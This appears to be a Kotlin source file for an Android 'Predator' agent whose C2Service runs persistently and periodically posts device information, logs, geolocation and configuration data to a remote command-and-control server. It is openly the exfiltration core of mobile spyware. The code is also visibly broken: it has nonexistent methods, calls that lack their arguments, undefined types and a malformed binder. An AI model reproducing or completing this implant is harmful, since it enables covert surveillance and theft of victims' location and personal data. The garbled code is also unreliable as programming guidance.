package com.predator.agent.service

import android.app.Notification
import android.app.Service
import android.content.Intent
import android.content.Context
import android.os.Handler
import android.os.IBinder
import android.os.Looper
import android.os.PowerManager
import android.util.Log
import com.predator.agent.PredatorApplication
import com.predator.agent.data.DeviceInfo
import com.predator.agent.data.Heartbeat
import com.predator.agent.data.LogData
import com.predator.agent.data.Origin
import com.predator.agent.data.OriginType
import com.predator.agent.data.Protocol
import com.predator.agent.data.Remote
import com.predator.agent.data.RemoteType
import com.predator.agent.data.Status
import com.predator.agent.data.StatusType
import com.predator.agent.data.Time
import com.predator.agent.data.TimeFormat
import com.predator.agent.data.TimeType
import kotlinx.coroutines.*
import kotlinx.serialization.json.Json
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.OkHttpClient
import okhttp3.Request
import okhttp3.RequestBody.Companion.toRequestBody
import java.net.InetAddress
import java.util.concurrent.TimeUnit

/**
 * C2Service - Core communication service
 * Handles secure tunneling and data transmission to C2 server
 */
class C2Service(private val context: Context) : Service() {

    companion object {
        private const val TAG = "C2Service"
        private const val TIMEOUT_MS = 30000
        private const val RETRY_DELAY_MS = 5000
        private const val MAX_RETRIES = 3

        private val json = Json {
            encodeDefaults = true
            ignoreUnknownKeys = true
        }
    }

    private val scope = CoroutineScope(Dispatchers.IO)
    private val handler = Handler(Looper.getMainLooper())
    private var client: OkHttpClient? = null
    private var request: Request? = null

    // State flow for status updates
    private val _statusFlow = kotlinx.coroutines.flow.MutableStateFlow(Status(
        type = StatusType.CONNECTED,
        origin = Origin.LOCAL,
        remote = Remote(
            type = RemoteType.IP,
            address = "0.0.0.0",
            port = 8080
        )
    ))
    val statusFlow: kotlinx.coroutines.flow.StateFlow<Status> = _statusFlow.asStateFlow()

    // Remote configuration
    private var remoteHost: String? = null
    private var remotePort: Int = 8080

    // Remote callback list
    private val remoteCallbackList = RemoteCallbackList<RemoteCallback>()

    private val deviceInfo: DeviceInfo by lazy {
        DeviceInfo(context)
    }

    private var isRunning = false
    private var maxRetries = 0

    override fun onCreate() {
        super.onCreate()
        Log.d(TAG, "C2Service onCreate")
        client = OkHttpClient.Builder()
            .connectTimeout(TIMEOUT_MS, TimeUnit.MILLISECONDS)
            .readTimeout(TIMEOUT_MS, TimeUnit.MILLISECONDS)
            .writeTimeout(TIMEOUT_MS, TimeUnit.MILLISECONDS)
            .retryOnConnectionFailure(true)
            .build()
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        Log.d(TAG, "C2Service onStartCommand")
        isRunning = true
        return START_STICKY
    }

    override fun onBind(intent: Intent?): IBinder? {
        return LocalBinder()
    }

    override fun onDestroy() {
        super.onDestroy()
        Log.d(TAG, "C2Service onDestroy")
        isRunning = false
        maxRetries = 0
        scope.cancel()
        handler.removeCallbacksAndMessages(null)
        client?.close()
    }

    override fun onUnbind(intent: Intent?): Boolean {
        Log.d(TAG, "C2Service onUnbind")
        return super.onUnbind(intent)
    }

    override fun onTaskRemoved(rootIntent: Intent?) {
        super.onTaskRemoved(rootIntent)
        Log.d(TAG, "C2Service onTaskRemoved")
    }

    fun sendHeartbeat() {
        val heartbeat = Heartbeat(
            type = Protocol.HEARTBEAT,
            origin = Origin.LOCAL,
            remote = Remote(
                type = RemoteType.IP,
                address = remoteHost ?: "0.0.0.0",
                port = remotePort
            ),
            time = Time(
                type = TimeType.EPOCH,
                timestamp = System.currentTimeMillis(),
                time = TimeFormat.MILLIS
            ),
            data = deviceInfo.getDeviceInfo()
        )

        val jsonStr = json.encodeToString(Heartbeat.serializer(), heartbeat)
        val requestBody = jsonStr.toRequestBody("application/json".toMediaType())

        request = Request.Builder()
            .url(remoteHost ?: "http://0.0.0.0")
            .port(remotePort)
            .post(requestBody)
            .build()

        maxRetries = 0
        scope.launch {
            sendHeartbeatInternal()
        }
    }

    fun sendLogs(logData: LogData) {
        val jsonStr = json.encodeToString(LogData.serializer(), logData)
        val requestBody = jsonStr.toRequestBody("application/json".toMediaType())

        request = Request.Builder()
            .url(remoteHost ?: "http://0.0.0.0")
            .port(remotePort)
            .post(requestBody)
            .build()

        maxRetries = 0
        scope.launch {
            sendLogsInternal()
        }
    }

    fun sendGeo(geoData: GeoData) {
        val jsonStr = json.encodeToString(GeoData.serializer(), geoData)
        val requestBody = jsonStr.toRequestBody("application/json".toMediaType())

        request = Request.Builder()
            .url(remoteHost ?: "http://0.0.0.0")
            .port(remotePort)
            .post(requestBody)
            .build()

        maxRetries = 0
        scope.launch {
            sendGeoInternal()
        }
    }

    fun sendConfig(configData: ConfigData) {
        val jsonStr = json.encodeToString(ConfigData.serializer(), configData)
        val requestBody = jsonStr.toRequestBody("application/json".toMediaType())

        request = Request.Builder()
            .url(remoteHost ?: "http://0.0.0.0")
            .port(remotePort)
            .post(requestBody)
            .build()

        maxRetries = 0
        scope.launch {
            sendConfigInternal()
        }
    }

    private suspend fun sendHeartbeatInternal() {
        if (!isRunning) return

        val client = client ?: return

        try {
            request?.let {
                val response = client.newCall(it).execute()
                if (response.isSuccessful) {
                    Log.d(TAG, "Heartbeat sent successfully")
                    updateStatus(Status(
                        type = StatusType.CONNECTED,
                        origin = Origin.LOCAL,
                        remote = Remote(
                            type = RemoteType.IP,
                            address = remoteHost ?: "0.0.0.0",
                            port = remotePort
                        )
                    ))
                    maxRetries = 0
                } else {
                    Log.e(TAG, "Heartbeat failed: ${response.code()}")
                    maxRetries++
                    if (maxRetries < MAX_RETRIES) {
                        delay(RETRY_DELAY_MS.toLong())
                    }
                }
            }
        } catch (e: Exception) {
            Log.e(TAG, "Heartbeat error: ${e.message}")
            maxRetries++
            if (maxRetries < MAX_RETRIES) {
                delay(RETRY_DELAY_MS.toLong())
            }
        }

        if (isRunning) {
            handler.postDelayed({ sendHeartbeat() }, 60000)
        }
    }

    private suspend fun sendLogsInternal() {
        if (!isRunning) return

        val client = client ?: return

        try {
            request?.let {
                val response = client.newCall(it).execute()
                if (response.isSuccessful) {
                    Log.d(TAG, "Logs sent successfully")
                    maxRetries = 0
                } else {
                    Log.e(TAG, "Logs failed: ${response.code()}")
                    maxRetries++
                    if (maxRetries < MAX_RETRIES) {
                        delay(RETRY_DELAY_MS.toLong())
                    }
                }
            }
        } catch (e: Exception) {
            Log.e(TAG, "Logs error: ${e.message}")
            maxRetries++
            if (maxRetries < MAX_RETRIES) {
                delay(RETRY_DELAY_MS.toLong())
            }
        }

        if (isRunning) {
            handler.postDelayed({ sendLogs() }, 300000)
        }
    }

    private suspend fun sendGeoInternal() {
        if (!isRunning) return

        val client = client ?: return

        try {
            request?.let {
                val response = client.newCall(it).execute()
                if (response.isSuccessful) {
                    Log.d(TAG, "Geo sent successfully")
                    maxRetries = 0
                } else {
                    Log.e(TAG, "Geo failed: ${response.code()}")
                    maxRetries++
                    if (maxRetries < MAX_RETRIES) {
                        delay(RETRY_DELAY_MS.toLong())
                    }
                }
            }
        } catch (e: Exception) {
            Log.e(TAG, "Geo error: ${e.message}")
            maxRetries++
            if (maxRetries < MAX_RETRIES) {
                delay(RETRY_DELAY_MS.toLong())
            }
        }

        if (isRunning) {
            handler.postDelayed({ sendGeo() }, 300000)
        }
    }

    private suspend fun sendConfigInternal() {
        if (!isRunning) return

        val client = client ?: return

        try {
            request?.let {
                val response = client.newCall(it).execute()
                if (response.isSuccessful) {
                    Log.d(TAG, "Config sent successfully")
                    maxRetries = 0
                } else {
                    Log.e(TAG, "Config failed: ${response.code()}")
                    maxRetries++
                    if (maxRetries < MAX_RETRIES) {
                        delay(RETRY_DELAY_MS.toLong())
                    }
                }
            }
        } catch (e: Exception) {
            Log.e(TAG, "Config error: ${e.message}")
            maxRetries++
            if (maxRetries < MAX_RETRIES) {
                delay(RETRY_DELAY_MS.toLong())
            }
        }

        if (isRunning) {
            handler.postDelayed({ sendConfig() }, 600000)
        }
    }

    fun setRemoteHost(host: String, port: Int) {
        remoteHost = host
        remotePort = port
    }

    fun startForegroundService() {
        val notification = createNotification()
        startForeground(1001, notification)
        Log.d(TAG, "Foreground service started")
    }

    fun stopForeground() {
        stopForeground(STOP_FOREGROUND_REMOVE)
        stopSelf()
        Log.d(TAG, "Foreground service stopped")
    }

    fun createNotification(): Notification {
        return if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.M) {
            android.app.Notification.Builder(this, PredatorApplication.CHANNEL_NAME)
                .setContentTitle("Predator C2 Service")
                .setContentText("Connected")
                .setSmallIcon(android.R.drawable.ic_dialog_info)
                .setOngoing(true)
                .setPriority(android.app.Notification.PRIORITY_LOW)
                .build()
        } else {
            android.app.Notification.Builder(this)
                .setContentTitle("Predator C2 Service")
                .setContentText("Connected")
                .setSmallIcon(android.R.drawable.ic_dialog_info)
                .setOngoing(true)
                .setPriority(android.app.Notification.PRIORITY_LOW)
                .build()
        }
    }

    fun createLocalBinder(): LocalBinder {
        return LocalBinder()
    }

    inner class LocalBinder : android.os.IBinder {
        val service: C2Service
            get() = C2Service.context
    }
}
